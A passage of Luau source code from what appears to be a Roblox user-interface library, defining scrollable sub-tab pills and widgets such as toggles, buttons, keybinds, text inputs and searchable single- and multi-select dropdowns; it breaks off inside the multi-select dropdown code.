			_pillScrollRight = pillScrollRight,
			_pagesHolder = make("Frame", { Position = UDim2.fromOffset(0, 88), Size = UDim2.new(1, 0, 1, -88), BackgroundTransparency = 1, Parent = page }),
			_subTabs = {},
			_activeSub = nil,
		}, Tab)
		tab:_setupPillScroll()

		hBtn.MouseButton1Click:Connect(function()
			win:_selectTab(tab)
		end)
		hBtn.MouseEnter:Connect(function()
			if win._activeTab ~= tab then
				BG.tabLook(win, tab, "hover")
			end
		end)
		hBtn.MouseLeave:Connect(function()
			BG.tabLook(win, tab, win._activeTab == tab and "active" or "idle")
		end)

		table.insert(self._tabs, tab)
		if BG.hotbarGlass(self) then
			BG.tabLook(self, tab, "idle", true)
		end
		if not self._activeTab then
			self:_selectTab(tab)
		end
		return tab
	end

	function Tab:_updatePillScroll()
		local scroll = self._pillScroll
		if not scroll then
			return
		end
		task.defer(function()
			if not scroll.Parent then
				return
			end
			local maxX = math.max(0, scroll.AbsoluteCanvasSize.X - scroll.AbsoluteWindowSize.X)
			local canScroll = maxX > 2
			if self._pillScrollLeft then
				self._pillScrollLeft.Visible = canScroll
				paint(self._pillScrollLeft, "TextColor3", scroll.CanvasPosition.X > 2 and "White" or "TextDim", true)
			end
			if self._pillScrollRight then
				self._pillScrollRight.Visible = canScroll
				paint(self._pillScrollRight, "TextColor3", scroll.CanvasPosition.X < maxX - 2 and "White" or "TextDim", true)
			end
			if not canScroll then
				scroll.CanvasPosition = Vector2.new(0, 0)
			end
		end)
	end

	function Tab:_scrollPillBy(delta)
		local scroll = self._pillScroll
		if not scroll then
			return
		end
		local maxX = math.max(0, scroll.AbsoluteCanvasSize.X - scroll.AbsoluteWindowSize.X)
		scroll.CanvasPosition = Vector2.new(math.clamp(scroll.CanvasPosition.X + delta, 0, maxX), 0)
		self:_updatePillScroll()
	end

	function Tab:_scrollPillIntoView(pill)
		local scroll = self._pillScroll
		if not scroll or not pill or not pill.Parent then
			return
		end
		task.defer(function()
			if not pill.Parent or not scroll.Parent then
				return
			end
			local maxX = math.max(0, scroll.AbsoluteCanvasSize.X - scroll.AbsoluteWindowSize.X)
			local relLeft = pill.AbsolutePosition.X - scroll.AbsolutePosition.X + scroll.CanvasPosition.X
			local relRight = relLeft + pill.AbsoluteSize.X
			local viewLeft = scroll.CanvasPosition.X
			local viewRight = viewLeft + scroll.AbsoluteWindowSize.X
			local nextX = scroll.CanvasPosition.X
			if relLeft < viewLeft + 4 then
				nextX = relLeft - 8
			elseif relRight > viewRight - 4 then
				nextX = relRight - scroll.AbsoluteWindowSize.X + 8
			end
			scroll.CanvasPosition = Vector2.new(math.clamp(nextX, 0, maxX), 0)
			self:_updatePillScroll()
		end)
	end

	function Tab:_setupPillScroll()
		local scroll = self._pillScroll
		local left = self._pillScrollLeft
		local right = self._pillScrollRight
		if not scroll then
			return
		end

		if left then
			left.MouseButton1Click:Connect(function()
				self:_scrollPillBy(-72)
			end)
			left.MouseEnter:Connect(function()
				tween(left, { BackgroundColor3 = C.NavHover })
			end)
			left.MouseLeave:Connect(function()
				tween(left, { BackgroundColor3 = C.WindowBg })
			end)
		end
		if right then
			right.MouseButton1Click:Connect(function()
				self:_scrollPillBy(72)
			end)
			right.MouseEnter:Connect(function()
				tween(right, { BackgroundColor3 = C.NavHover })
			end)
			right.MouseLeave:Connect(function()
				tween(right, { BackgroundColor3 = C.WindowBg })
			end)
		end

		scroll:GetPropertyChangedSignal("AbsoluteCanvasSize"):Connect(function()
			self:_updatePillScroll()
		end)
		scroll:GetPropertyChangedSignal("AbsoluteWindowSize"):Connect(function()
			self:_updatePillScroll()
		end)
		scroll:GetPropertyChangedSignal("CanvasPosition"):Connect(function()
			self:_updatePillScroll()
		end)

		trackConn(
			self._window,
			UserInputService.InputChanged:Connect(function(input)
				if input.UserInputType ~= Enum.UserInputType.MouseWheel then
					return
				end
				if not scroll.Visible or not self._page.Visible then
					return
				end
				local mouse = UserInputService:GetMouseLocation()
				local inset = GuiService:GetGuiInset()
				local pos = Vector2.new(mouse.X - inset.X, mouse.Y - inset.Y)
				local sPos, sSize = scroll.AbsolutePosition, scroll.AbsoluteSize
				if pos.X >= sPos.X and pos.X <= sPos.X + sSize.X and pos.Y >= sPos.Y and pos.Y <= sPos.Y + sSize.Y then
					self:_scrollPillBy(-input.Position.Z * 72 * 0.5)
				end
			end)
		)
	end

	function Tab:_selectSub(sub)
		if self._activeSub == sub then
			return
		end
		local prev = self._activeSub
		self._activeSub = sub
		if prev then
			prev._page.Visible = false
			paint(prev._pill, "BackgroundColor3", "WindowBg")
			paint(prev._pill, "TextColor3", "TextGray")
		end
		sub._page.Visible = true
		paint(sub._pill, "BackgroundColor3", "PillActive")
		paint(sub._pill, "TextColor3", "White")
		self:_scrollPillIntoView(sub._pill)
	end

	function Tab:AddSubTab(name)
		name = tostring(name or "General")
		local tab = self
		local pill = make("TextButton", {
			Text = name,
			Font = Enum.Font.GothamMedium,
			TextSize = 12,
			TextColor3 = C.TextGray,
			BackgroundColor3 = C.WindowBg,
			Size = UDim2.new(0, 0, 0, 24),
			AutomaticSize = Enum.AutomaticSize.X,
			Parent = self._pillRow,
		})
		autoOrder(pill)
		corner(pill, 6)
		pad(pill, 0, 0, 12, 12)
		table.insert(tab._window._noDrag, pill)
		local page = make("ScrollingFrame", {
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			Visible = false,
			CanvasSize = UDim2.new(0, 0, 0, 0),
			AutomaticCanvasSize = Enum.AutomaticSize.Y,
			ScrollingDirection = Enum.ScrollingDirection.Y,
			ScrollBarThickness = 2,
			ScrollBarImageColor3 = C.Border,
			Parent = self._pagesHolder,
		})
		pad(page, 12, 16, 16, 16)
		table.insert(tab._window._noDrag, page)
		local card = make("Frame", { Size = UDim2.new(1, -32, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundColor3 = C.CardBg, Parent = page })
		corner(card, 10)
		stroke(card)
		pad(card, 14, 14, 16, 16)
		make("UIListLayout", { FillDirection = Enum.FillDirection.Vertical, SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 8), Parent = card })
		local sub = setmetatable({ _tab = tab, _window = tab._window, _pill = pill, _page = page, _card = card }, SubTab)
		pill.MouseButton1Click:Connect(function()
			tab:_selectSub(sub)
		end)
		pill.MouseEnter:Connect(function()
			if tab._activeSub ~= sub then
				tween(pill, { BackgroundColor3 = C.NavHover })
			end
		end)
		pill.MouseLeave:Connect(function()
			tween(pill, { BackgroundColor3 = tab._activeSub == sub and C.PillActive or C.WindowBg })
		end)
		table.insert(self._subTabs, sub)
		if not self._activeSub then
			self:_selectSub(sub)
		end
		self:_updatePillScroll()
		return sub
	end

	local function newRow(card, h)
		local r = make("Frame", { Size = UDim2.new(1, 0, 0, h), BackgroundTransparency = 1, Parent = card })
		autoOrder(r)
		return r
	end
	local function rowLabels(row, name, desc, rr)
		rr = rr or 0
		make("TextLabel", {
			Text = name,
			Font = Enum.Font.GothamMedium,
			TextSize = 13,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(0, 0),
			Size = desc and UDim2.new(1, -rr, 0, 14) or UDim2.new(1, -rr, 1, 0),
			Parent = row,
		})
		if not desc then
			return
		end
		make("TextLabel", {
			Text = desc,
			Font = Enum.Font.Gotham,
			TextSize = 11,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(0, 16),
			Size = UDim2.new(1, -rr, 0, 12),
			Parent = row,
		})
	end

	function SubTab:AddToggle(opts)
		opts = opts or {}
		local value = opts.Default == true
		local row = newRow(self._card, 30)
		rowLabels(row, opts.Name or "Toggle", opts.Description, 44)
		local pill = make(
			"TextButton",
			{ Text = "", Size = UDim2.fromOffset(34, 18), AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, 0, 0.5, 0), BackgroundColor3 = C.Badge, Parent = row }
		)
		circle(pill)
		local pillOutline = stroke(pill, C.Accent)
		pillOutline.Thickness = 1.2
		local pillHalo = stroke(pill, C.Accent)
		pillHalo.Thickness = 3.5
		pillHalo.Transparency = 0.88
		local knob =
			make("Frame", { Size = UDim2.fromOffset(14, 14), AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 2, 0.5, 0), BackgroundColor3 = C.KnobOff, Parent = pill })
		circle(knob)
		local function render(a)
			local kp = value and UDim2.new(0, 18, 0.5, 0) or UDim2.new(0, 2, 0.5, 0)
			paint(pill, "BackgroundColor3", value and "Accent" or "Badge", not a)
			paint(knob, "BackgroundColor3", value and "KnobAccent" or "KnobOff", not a)
			if a then
				tween(pillOutline, { Transparency = value and 0.15 or 0.55 })
				tween(pillHalo, { Transparency = value and 0.78 or 0.9 })
			else
				pillOutline.Transparency = value and 0.15 or 0.55
				pillHalo.Transparency = value and 0.78 or 0.9
			end
			if a then
				tween(knob, { Position = kp })
			else
				knob.Position = kp
			end
		end
		local function set(v)
			v = v == true
			if v == value then
				return
			end
			value = v
			render(true)
			fire(opts.Callback, value)
		end
		pill.MouseButton1Click:Connect(function()
			set(not value)
		end)
		render(false)
		return registerFlag(opts.Flag, "toggle", {
			Set = function(_, v)
				set(v)
			end,
			Get = function()
				return value
			end,
		})
	end

	function SubTab:AddButton(opts)
		opts = opts or {}
		local primary = opts.Primary == true or opts.Style == "primary"
		local btn = make("TextButton", {
			Text = opts.Name or "Button",
			Font = Enum.Font.GothamMedium,
			TextSize = 12,
			TextColor3 = primary and C.AccentText or C.TextGray,
			Size = UDim2.new(1, 0, 0, 28),
			BackgroundColor3 = primary and C.Accent or C.Element,
			Parent = self._card,
		})
		autoOrder(btn)
		corner(btn, 6)
		if primary then
			btn.Font = Enum.Font.GothamBold
		end
		btn.MouseEnter:Connect(function()
			if primary then
				tween(btn, { BackgroundTransparency = 0.14 })
			else
				tween(btn, { BackgroundColor3 = C.ElementHover })
			end
		end)
		btn.MouseLeave:Connect(function()
			if primary then
				tween(btn, { BackgroundTransparency = 0 })
			else
				tween(btn, { BackgroundColor3 = C.Element })
			end
		end)
		btn.MouseButton1Click:Connect(function()
			fire(opts.Callback)
		end)
		return btn
	end

	function SubTab:AddSection(opts)
		if type(opts) == "string" then
			opts = { Name = opts }
		end
		opts = opts or {}
		local row = make("Frame", { Size = UDim2.new(1, 0, 0, 22), BackgroundTransparency = 1, Parent = self._card })
		autoOrder(row)
		corner(make("Frame", { AnchorPoint = Vector2.new(0, 1), Position = UDim2.new(0, 0, 1, -4), Size = UDim2.fromOffset(3, 11), BackgroundColor3 = C.Accent, Parent = row }), 2)
		make("TextLabel", {
			Text = string.upper(tostring(opts.Name or "Section")),
			Font = Enum.Font.GothamBold,
			TextSize = 10,
			TextColor3 = C.TextGray,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextYAlignment = Enum.TextYAlignment.Bottom,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(9, 0),
			Size = UDim2.new(1, -9, 1, -3),
			Parent = row,
		})
		make("Frame", { Position = UDim2.new(0, 0, 1, -1), Size = UDim2.new(1, 0, 0, 1), BackgroundColor3 = C.Border, Parent = row })
		local accentUnderline = make("Frame", { Position = UDim2.new(0, 0, 1, -1), Size = UDim2.fromOffset(28, 1), BackgroundColor3 = C.Accent, Parent = row })
		return row
	end

	function SubTab:AddDivider()
		local row = make("Frame", { Size = UDim2.new(1, 0, 0, 9), BackgroundTransparency = 1, Parent = self._card })
		autoOrder(row)
		make("Frame", { AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 0, 0.5, 0), Size = UDim2.new(1, 0, 0, 1), BackgroundColor3 = C.Border, Parent = row })
		return row
	end

	function SubTab:AddLabel(opts)
		if type(opts) == "string" then
			opts = { Text = opts }
		end
		opts = opts or {}
		local lbl = make("TextLabel", {
			Text = tostring(opts.Text or "Label"),
			Font = Enum.Font.GothamMedium,
			TextSize = 13,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Size = UDim2.new(1, 0, 0, 16),
			Parent = self._card,
		})
		autoOrder(lbl)
		return {
			Set = function(_, t)
				lbl.Text = tostring(t)
			end,
			Get = function()
				return lbl.Text
			end,
			Instance = lbl,
		}
	end

	function SubTab:AddParagraph(opts)
		opts = opts or {}
		local card = make("Frame", { Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1, Parent = self._card })
		autoOrder(card)
		make("UIListLayout", { FillDirection = Enum.FillDirection.Vertical, SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 3), Parent = card })
		if opts.Title then
			make("TextLabel", {
				Text = tostring(opts.Title),
				Font = Enum.Font.GothamMedium,
				TextSize = 13,
				TextColor3 = C.White,
				TextXAlignment = Enum.TextXAlignment.Left,
				BackgroundTransparency = 1,
				Size = UDim2.new(1, 0, 0, 16),
				LayoutOrder = 1,
				Parent = card,
			})
		end
		local body = make("TextLabel", {
			Text = tostring(opts.Text or opts.Content or ""),
			Font = Enum.Font.Gotham,
			TextSize = 11,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextYAlignment = Enum.TextYAlignment.Top,
			TextWrapped = true,
			AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundTransparency = 1,
			Size = UDim2.new(1, 0, 0, 0),
			LayoutOrder = 2,
			Parent = card,
		})
		return {
			Set = function(_, t)
				body.Text = tostring(t)
			end,
			Get = function()
				return body.Text
			end,
			Instance = body,
		}
	end

	function SubTab:AddKeybind(opts)
		opts = opts or {}
		local key = opts.Default
		if typeof(key) ~= "EnumItem" then
			key = nil
		end
		local row = newRow(self._card, 30)
		rowLabels(row, opts.Name or "Keybind", opts.Description, 80)
		local btn = make("TextButton", {
			Text = key and key.Name or "None",
			Font = Enum.Font.GothamMedium,
			TextSize = 11,
			TextColor3 = C.TextGray,
			Size = UDim2.fromOffset(70, 22),
			AnchorPoint = Vector2.new(1, 0.5),
			Position = UDim2.new(1, 0, 0.5, 0),
			BackgroundColor3 = C.Element,
			Parent = row,
		})
		corner(btn, 6)
		local listening = false
		local conn
		local function setKey(k)
			if k ~= nil and typeof(k) ~= "EnumItem" then
				return
			end
			key = k
			btn.Text = key and key.Name or "None"
			fire(opts.Callback, key)
		end
		local function stopListening()
			listening = false
			if conn then
				conn:Disconnect()
				conn = nil
			end
			btn.Text = key and key.Name or "None"
			tween(btn, { BackgroundColor3 = C.Element, TextColor3 = C.TextGray })
		end
		btn.MouseEnter:Connect(function()
			if not listening then
				tween(btn, { BackgroundColor3 = C.ElementHover })
			end
		end)
		btn.MouseLeave:Connect(function()
			if not listening then
				tween(btn, { BackgroundColor3 = C.Element })
			end
		end)
		btn.MouseButton1Click:Connect(function()
			if listening then
				stopListening()
				return
			end
			listening = true
			btn.Text = "..."
			tween(btn, { BackgroundColor3 = C.PillActive, TextColor3 = C.White })
			conn = UserInputService.InputBegan:Connect(function(input, gp)
				if gp then
					return
				end
				if input.UserInputType == Enum.UserInputType.Keyboard then
					if input.KeyCode == Enum.KeyCode.Escape then
						setKey(nil)
					else
						setKey(input.KeyCode)
					end
					stopListening()
				elseif input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.MouseButton2 then
					stopListening()
				end
			end)
		end)
		local pressConn = UserInputService.InputBegan:Connect(function(input, gp)
			if gp or listening or not key then
				return
			end
			if UserInputService:GetFocusedTextBox() then
				return
			end
			if input.KeyCode == key then
				fire(opts.OnPress or opts.Pressed, key)
			end
		end)
		table.insert(self._window._noDrag, btn)
		trackConn(self._window, pressConn)
		return registerFlag(opts.Flag, "keybind", {
			Set = function(_, k)
				setKey(k)
			end,
			Get = function()
				return key
			end,
			_connections = { pressConn },
		})
	end

	function SubTab:AddInput(opts)
		opts = opts or {}
		local row = newRow(self._card, 30)
		rowLabels(row, opts.Name or "Input", opts.Description, 120)
		local holder =
			make("Frame", { Size = UDim2.fromOffset(110, 22), AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, 0, 0.5, 0), BackgroundColor3 = C.Element, Parent = row })
		corner(holder, 6)
		local box = make("TextBox", {
			Text = opts.Default or "",
			PlaceholderText = opts.Placeholder or "...",
			PlaceholderColor3 = C.Placeholder,
			Font = Enum.Font.Gotham,
			TextSize = 12,
			TextColor3 = C.TextGray,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			ClearTextOnFocus = false,
			ClipsDescendants = true,
			Position = UDim2.fromOffset(8, 0),
			Size = UDim2.new(1, -30, 1, 0),
			Parent = holder,
		})
		inputIcon(holder)
		box.FocusLost:Connect(function(ep)
			fire(opts.Callback, box.Text, ep)
		end)
		return registerFlag(opts.Flag, "input", {
			Set = function(_, t)
				box.Text = tostring(t)
			end,
			Get = function()
				return box.Text
			end,
		})
	end

	local function runIsInside(btn, closeDD, input, list)
		if not (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) then
			return 3
		end
		local pos = Vector2.new(input.Position.X, input.Position.Y)
		if not isInside(btn, pos) and not isInside(list, pos) then
			closeDD()
		end
	end
	local function runCloseDD(btn, closeDD, repo, sp)
		local bp, bs = btn.AbsolutePosition, btn.AbsoluteSize
		local pp, ps = sp.AbsolutePosition, sp.AbsoluteSize
		if bp.Y + bs.Y < pp.Y or bp.Y > pp.Y + ps.Y then
			closeDD()
		else
			repo()
		end
	end
	function SubTab:AddDropdown(opts)
		opts = opts or {}
		local options = opts.Options or {}
		local value = opts.Default or options[1] or ""
		local maxVisible = math.max(1, math.floor(opts.MaxVisible or 5))
		local searchable = opts.Searchable == true
		local row = newRow(self._card, 30)
		rowLabels(row, opts.Name or "Dropdown", opts.Description, 130)
		local btn = make(
			"TextButton",
			{ Text = "", Size = UDim2.fromOffset(120, 22), AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, 0, 0.5, 0), BackgroundColor3 = C.Element, Parent = row }
		)
		corner(btn, 6)
		local vl = make("TextLabel", {
			Text = tostring(value),
			Font = Enum.Font.Gotham,
			TextSize = 12,
			TextColor3 = C.TextGray,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(8, 0),
			Size = UDim2.new(1, -26, 1, 0),
			Parent = btn,
		})
		sortIcon(btn)
		local win = self._window
		local sp = self._page
		local tp = self._tab._page
		local list = make(
			"Frame",
			{
				Visible = false,
				Active = true,
				Position = UDim2.fromOffset(0, 0),
				Size = UDim2.new(0, 160, 0, 0),
				BackgroundColor3 = C.Element,
				ClipsDescendants = true,
				ZIndex = 100,
				Parent = win.ScreenGui,
			}
		)
		corner(list, 6)
		stroke(list)
		table.insert(win._noDrag, list)
		local sb
		local fq = ""
		if searchable then
			local sh = make("Frame", { Position = UDim2.fromOffset(4, 4), Size = UDim2.new(1, -8, 0, 26 - 4), BackgroundColor3 = C.WindowBg, ZIndex = 101, Parent = list })
			corner(sh, 4)
			sb = make("TextBox", {
				Text = "",
				PlaceholderText = "Search...",
				PlaceholderColor3 = C.Placeholder,
				Font = Enum.Font.Gotham,
				TextSize = 11,
				TextColor3 = C.White,
				TextXAlignment = Enum.TextXAlignment.Left,
				BackgroundTransparency = 1,
				ClearTextOnFocus = false,
				Position = UDim2.fromOffset(8, 0),
				Size = UDim2.new(1, -16, 1, 0),
				ZIndex = 102,
				Parent = sh,
			})
		end
		local sf = make("ScrollingFrame", {
			Position = UDim2.fromOffset(0, searchable and 26 or 0),
			Size = UDim2.new(1, 0, 1, searchable and -26 or 0),
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			CanvasSize = UDim2.new(0, 0, 0, 0),
			AutomaticCanvasSize = Enum.AutomaticSize.Y,
			ScrollingDirection = Enum.ScrollingDirection.Y,
			ScrollBarThickness = 3,
			ScrollBarImageColor3 = C.Border,
			ZIndex = 101,
			Parent = list,
		})
		pad(sf, 4, 4, 4, 4)
		make("UIListLayout", { FillDirection = Enum.FillDirection.Vertical, SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 2), Parent = sf })
		local open = false
		local cg = 0
		local oc = {}
		local co = options
		local ob = {}
		local function repo()
			local inset = GuiService:GetGuiInset()
			local p, s = btn.AbsolutePosition, btn.AbsoluteSize
			list.Position = UDim2.fromOffset(p.X + inset.X + s.X - 160, p.Y + inset.Y + s.Y + 4)
		end
		local function calcH()
			local fc = 0
			for _, o in ipairs(co) do
				if fq == "" or string.find(string.lower(tostring(o)), string.lower(fq), 1, true) then
					fc = fc + 1
				end
			end
			local vc = math.min(math.max(fc, 1), maxVisible)
			return vc * 22 + math.max(vc - 1, 0) * 2 + 8 + (searchable and 26 or 0)
		end
		local function closeDD()
			if not open then
				return
			end
			open = false
			cg = cg + 1
			for _, c in ipairs(oc) do
				c:Disconnect()
			end
			table.clear(oc)
			tween(list, { Size = UDim2.new(0, 160, 0, 0) })
			local g = cg
			task.delay(0.16, function()
				if g == cg and not open then
					list.Visible = false
				end
			end)
		end
		local function rebuild()
			for _, b in ipairs(ob) do
				if b and b.Parent then
					b:Destroy()
				end
			end
			table.clear(ob)
			for _, o in ipairs(co) do
				local os = tostring(o)
				if not (fq == "" or string.find(string.lower(os), string.lower(fq), 1, true)) then
					continue
				end
				local ob2 = make(
					"TextButton",
					{ Text = os, Font = Enum.Font.Gotham, TextSize = 12, TextColor3 = C.TextGray, Size = UDim2.new(1, -8, 0, 22), BackgroundColor3 = C.Element, Parent = sf }
				)
				autoOrder(ob2)
				corner(ob2, 4)
				make("UIPadding", { PaddingLeft = UDim.new(0, 8), Parent = ob2 })
				ob2.TextXAlignment = Enum.TextXAlignment.Left
				ob2.MouseEnter:Connect(function()
					tween(ob2, { BackgroundColor3 = C.ElementHover, TextColor3 = C.White })
				end)
				ob2.MouseLeave:Connect(function()
					tween(ob2, { BackgroundColor3 = C.Element, TextColor3 = C.TextGray })
				end)
				ob2.MouseButton1Click:Connect(function()
					value = o
					vl.Text = os
					closeDD()
					fire(opts.Callback, o)
				end)
				table.insert(ob, ob2)
			end
		end
		if sb then
			sb:GetPropertyChangedSignal("Text"):Connect(function()
				fq = sb.Text
				rebuild()
				if open then
					tween(list, { Size = UDim2.new(0, 160, 0, calcH()) })
				end
			end)
		end
		rebuild()
		local function setOpen(o)
			if open == o then
				return
			end
			if o then
				open = true
				cg = cg + 1
				repo()
				list.Visible = true
				tween(list, { Size = UDim2.new(0, 160, 0, calcH()) })
				table.insert(
					oc,
					btn:GetPropertyChangedSignal("AbsolutePosition"):Connect(function()
						runCloseDD(btn, closeDD, repo, sp)
					end)
				)
				table.insert(
					oc,
					sp:GetPropertyChangedSignal("Visible"):Connect(function()
						if not sp.Visible then
							closeDD()
						end
					end)
				)
				table.insert(
					oc,
					tp:GetPropertyChangedSignal("Visible"):Connect(function()
						if not tp.Visible then
							closeDD()
						end
					end)
				)
				table.insert(
					oc,
					UserInputService.InputBegan:Connect(function(input)
						local exitBranch = runIsInside(btn, closeDD, input, list)
						if exitBranch == 3 then
							return
						end
					end)
				)
			else
				closeDD()
			end
		end
		btn.MouseButton1Click:Connect(function()
			setOpen(not open)
		end)
		btn.MouseEnter:Connect(function()
			tween(btn, { BackgroundColor3 = C.ElementHover })
		end)
		btn.MouseLeave:Connect(function()
			tween(btn, { BackgroundColor3 = C.Element })
		end)
		return registerFlag(opts.Flag, "dropdown", {
			Set = function(_, o)
				value = o
				vl.Text = tostring(o)
			end,
			Get = function()
				return value
			end,
			SetOptions = function(_, no)
				co = no or {}
				local se = false
				for _, o in ipairs(co) do
					if o == value then
						se = true
						break
					end
				end
				if not se and co[1] then
					value = co[1]
					vl.Text = tostring(value)
				end
				rebuild()
				if open then
					tween(list, { Size = UDim2.new(0, 160, 0, calcH()) })
				end
			end,
			Refresh = function()
				rebuild()
			end,
		})
	end

	function SubTab:AddMultiDropdown(opts)
		opts = opts or {}
		local options = opts.Options or {}
		local maxVisible = math.max(1, math.floor(opts.MaxVisible or 5))
		local searchable = opts.Searchable == true
		local selected = {}
		if type(opts.Default) == "table" then
			for _, o in ipairs(opts.Default) do
				selected[o] = true
			end
		end
		local row = newRow(self._card, 30)
		rowLabels(row, opts.Name or "Dropdown", opts.Description, 130)
		local btn = make(
			"TextButton",
			{ Text = "", Size = UDim2.fromOffset(120, 22), AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, 0, 0.5, 0), BackgroundColor3 = C.Element, Parent = row }
		)
		corner(btn, 6)
		local vl = make("TextLabel", {
			Text = "None",
			Font = Enum.Font.Gotham,
			TextSize = 12,
			TextColor3 = C.TextGray,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(8, 0),
			Size = UDim2.new(1, -26, 1, 0),
			Parent = btn,
		})
		sortIcon(btn)
		local win = self._window
		local sp = self._page
		local tp = self._tab._page
		local list = make(
			"Frame",
			{
				Visible = false,
				Active = true,
				Position = UDim2.fromOffset(0, 0),
				Size = UDim2.new(0, 160, 0, 0),
				BackgroundColor3 = C.Element,
				ClipsDescendants = true,
				ZIndex = 100,
				Parent = win.ScreenGui,
			}
		)
		corner(list, 6)
		stroke(list)
		table.insert(win._noDrag, list)
		local sb
		local fq = ""
		if searchable then
			local sh = make("Frame", { Position = UDim2.fromOffset(4, 4), Size = UDim2.new(1, -8, 0, 26 - 4), BackgroundColor3 = C.WindowBg, ZIndex = 101, Parent = list })
			corner(sh, 4)
			sb = make("TextBox", {
				Text = "",
				PlaceholderText = "Search...",
				PlaceholderColor3 = C.Placeholder,
				Font = Enum.Font.Gotham,
				TextSize = 11,
				TextColor3 = C.White,
				TextXAlignment = Enum.TextXAlignment.Left,
				BackgroundTransparency = 1,
				ClearTextOnFocus = false,
				Position = UDim2.fromOffset(8, 0),
				Size = UDim2.new(1, -16, 1, 0),
				ZIndex = 102,
				Parent = sh,
			})
		end
		local sf = make("ScrollingFrame", {
			Position = UDim2.fromOffset(0, searchable and 26 or 0),
			Size = UDim2.new(1, 0, 1, searchable and -26 or 0),
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			CanvasSize = UDim2.new(0, 0, 0, 0),
			AutomaticCanvasSize = Enum.AutomaticSize.Y,
			ScrollingDirection = Enum.ScrollingDirection.Y,
			ScrollBarThickness = 3,
			ScrollBarImageColor3 = C.Border,
			ZIndex = 101,
			Parent = list,
		})
		pad(sf, 4, 4, 4, 4)
		make("UIListLayout", { FillDirection = Enum.FillDirection.Vertical, SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 2), Parent = sf })
		local open = false
		local cg = 0
		local oc = {}
		local co = options
		local ob = {}
		local function selectedList()
			local out = {}
			for _, o in ipairs(co) do
				if selected[o] then
					table.insert(out, o)
				end
			end
			return out
		end
		local function updateSummary()
			local sel = selectedList()
			if #sel == 0 then
				vl.Text = "None"
			elseif #sel == 1 then
				vl.Text = tostring(sel[1])
			else
				vl.Text = #sel .. " selected"
			end
		end
		local function repo()
			local inset = GuiService:GetGuiInset()
			local p, s = btn.AbsolutePosition, btn.AbsoluteSize
			list.Position = UDim2.fromOffset(p.X + inset.X + s.X - 160, p.Y + inset.Y + s.Y + 4)
		end
		local function calcH()
			local fc = 0
			for _, o in ipairs(co) do
				if fq == "" or string.find(string.lower(tostring(o)), string.lower(fq), 1, true) then
					fc = fc + 1
				end
			end
			local vc = math.min(math.max(fc, 1), maxVisible)
			return vc * 22 + math.max(vc - 1, 0) * 2 + 8 + (searchable and 26 or 0)
		end
		local function closeDD()
			if not open then
				return
			end
			open = false
			cg = cg + 1
			for _, c in ipairs(oc) do
				c:Disconnect()
			end
			table.clear(oc)
			tween(list, { Size = UDim2.new(0, 160, 0, 0) })
			local g = cg
			task.delay(0.16, function()
				if g == cg and not open then
					list.Visible = false
				end
			end)
		end
		local function rebuild()
			for _, b in ipairs(ob) do
				if b and b.Parent then
					b:Destroy()
				end
			end
			table.clear(ob)
			for _, o in ipairs(co) do
				local os = tostring(o)
				if not (fq == "" or string.find(string.lower(os), string.lower(fq), 1, true)) then
					continue
				end
				local ob2 = make("TextButton", { Text = "", Size = UDim2.new(1, -8, 0, 22), BackgroundColor3 = C.Element, Parent = sf })
				autoOrder(ob2)
				corner(ob2, 4)
				local box = make(
					"Frame",
					{
						AnchorPoint = Vector2.new(0, 0.5),
						Position = UDim2.new(0, 8, 0.5, 0),
						Size = UDim2.fromOffset(12, 12),
						BackgroundColor3 = selected[o] and C.White or C.Badge,
						Parent = ob2,
					}
				)
				corner(box, 3)
				local check = make("TextLabel", {
					Text = "✓",
					Font = Enum.Font.GothamBold,
					TextSize = 10,
					TextColor3 = C.KnobOn,
					BackgroundTransparency = 1,
					Size = UDim2.fromScale(1, 1),
					Visible = selected[o] == true,
					Parent = box,
				})
				make("TextLabel", {
					Text = os,
					Font = Enum.Font.Gotham,
					TextSize = 12,
					TextColor3 = selected[o] and C.White or C.TextGray,
					TextXAlignment = Enum.TextXAlignment.Left,
					TextTruncate = Enum.TextTruncate.AtEnd,
					BackgroundTransparency = 1,
					Position = UDim2.fromOffset(26, 0),
					Size = UDim2.new(1, -32, 1, 0),
					Parent = ob2,
				})
				ob2.MouseEnter:Connect(function()
					if not selected[o] then
						tween(ob2, { BackgroundColor3 = C.ElementHover })
					end
				end)
				ob2.MouseLeave:Connect(function()
					tween(ob2, { BackgroundColor3 = C.Element })
				end)
				ob2.MouseButton1Click:Connect(function()
					selected[o] = not selected[o] or nil
					box.BackgroundColor3 = selected[o] and C.White or C.Badge
